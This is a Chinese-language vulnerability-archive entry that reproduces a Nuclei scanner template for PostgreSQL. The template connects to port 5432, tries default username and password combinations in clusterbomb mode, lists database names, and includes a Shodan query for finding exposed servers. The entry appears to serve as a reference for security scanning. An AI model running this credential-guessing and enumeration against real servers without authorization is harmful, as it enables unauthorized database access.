---
title: 'pgsql-list-database: PostgreSQL List Database'
cve: ''
severity: 高危
type: ''
vendor: postgresql
product: PostgreSQL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-list-database.yaml
biupoc_url: https://poc.biu.life/ti/pzKh044lC4sHBEhizF8D_lZZOESpe0mv91eRWkslJckX6s2PtgVQAn6ldGrFpl-8xaLxJZb9qGyZXZ5koWk
references:
- https://stackoverflow.com/questions/37377642/how-to-list-databases-in-terminal-in-postgressql
- https://www.atlassian.com/data/admin/how-to-list-databases-and-tables-in-postgresql-using-psql
- https://dba.stackexchange.com/questions/1285/how-do-i-list-all-databases-and-tables-using-psql
- https://hasura.io/blog/top-psql-commands-and-flags-you-need-to-know-postgresql
- https://medium.com/the-table-sql-and-devtalk/three-easy-ways-to-list-databases-in-postgresql-07d51775d8ae
- https://dataedo.com/kb/query/postgresql/list-databases
- https://www.geeksforgeeks.org/postgresql/postgresql-show-databases/
- https://kinsta.com/blog/postgres-list-databases/
- https://www.dbvis.com/thetable/postgres-list-databases/
- https://www.postgresql.org/docs/current/app-psql.html
- https://www.strongdm.com/blog/postgres-list-databases
- https://www.devart.com/dbforge/postgresql/studio/how-to-list-all-databases-in-postgresql.html
---

# pgsql-list-database: PostgreSQL List Database

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pzKh044lC4sHBEhizF8D_lZZOESpe0mv91eRWkslJckX6s2PtgVQAn6ldGrFpl-8xaLxJZb9qGyZXZ5koWk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PostgreSQL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A single Postgres server process can manage multiple databases at the same time. Each database is stored as a separate set of files in its own directory within the server’s data directory.

## PoC

```yaml
id: pgsql-list-database

info:
  name: PostgreSQL List Database
  author: pussycat0x
  severity: high
  description: |
    A single Postgres server process can manage multiple databases at the same time. Each database is stored as a separate set of files in its own directory within the server’s data directory.
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md#postgresql-list-password-hashes
    - https://launchbylunch.com/posts/2024/Jan/16/postgres-password-encryption/#postgresql-password-encryption-scram-sha-256
  metadata:
    verified: true
    max-request: 8
    shodan-query: "product:\"PostgreSQL\""
  tags: js,network,postgresql,authenticated,enum,discovery
javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      const postgres = require('nuclei/postgres');
      const client = new postgres.PGClient;
      connected =  client.ExecuteQuery(Host, Port, User, Pass, Db, "SELECT datname FROM pg_database");
      Export(connected);

    args:
      Host: "{{Host}}"
      Port: 5432
      User: "{{usernames}}"
      Pass: "{{password}}"
      Db: "{{database}}"

    payloads:
      usernames:
        - postgres
        - admin
      password:
        - postgres
        -
        - 123
        - amber
      database:
        - postgres

    attack: clusterbomb

    extractors:
      - type: json
        json:
          - '.Rows[].datname'
# digest: 4a0a00473045022053b3dbc5db1648834fd91191e6faa3aa171722c596c51f5a9039b436b91bc6e2022100d005b1b3235f19295a96cfc6c75efce0ccf212ff65f4e322740564ebb2978d54:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pgsql-list-database-postgresql-list-database.yaml`](../../pocs/2025/2025_pgsql-list-database-postgresql-list-database.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/pgsql/pgsql-list-database.yaml
- https://stackoverflow.com/questions/37377642/how-to-list-databases-in-terminal-in-postgressql
- https://www.atlassian.com/data/admin/how-to-list-databases-and-tables-in-postgresql-using-psql
- https://dba.stackexchange.com/questions/1285/how-do-i-list-all-databases-and-tables-using-psql
- https://hasura.io/blog/top-psql-commands-and-flags-you-need-to-know-postgresql
- https://medium.com/the-table-sql-and-devtalk/three-easy-ways-to-list-databases-in-postgresql-07d51775d8ae
- https://dataedo.com/kb/query/postgresql/list-databases
- https://www.geeksforgeeks.org/postgresql/postgresql-show-databases/
- https://kinsta.com/blog/postgres-list-databases/
- https://www.dbvis.com/thetable/postgres-list-databases/
- https://www.postgresql.org/docs/current/app-psql.html
- https://www.strongdm.com/blog/postgres-list-databases
- https://www.devart.com/dbforge/postgresql/studio/how-to-list-all-databases-in-postgresql.html
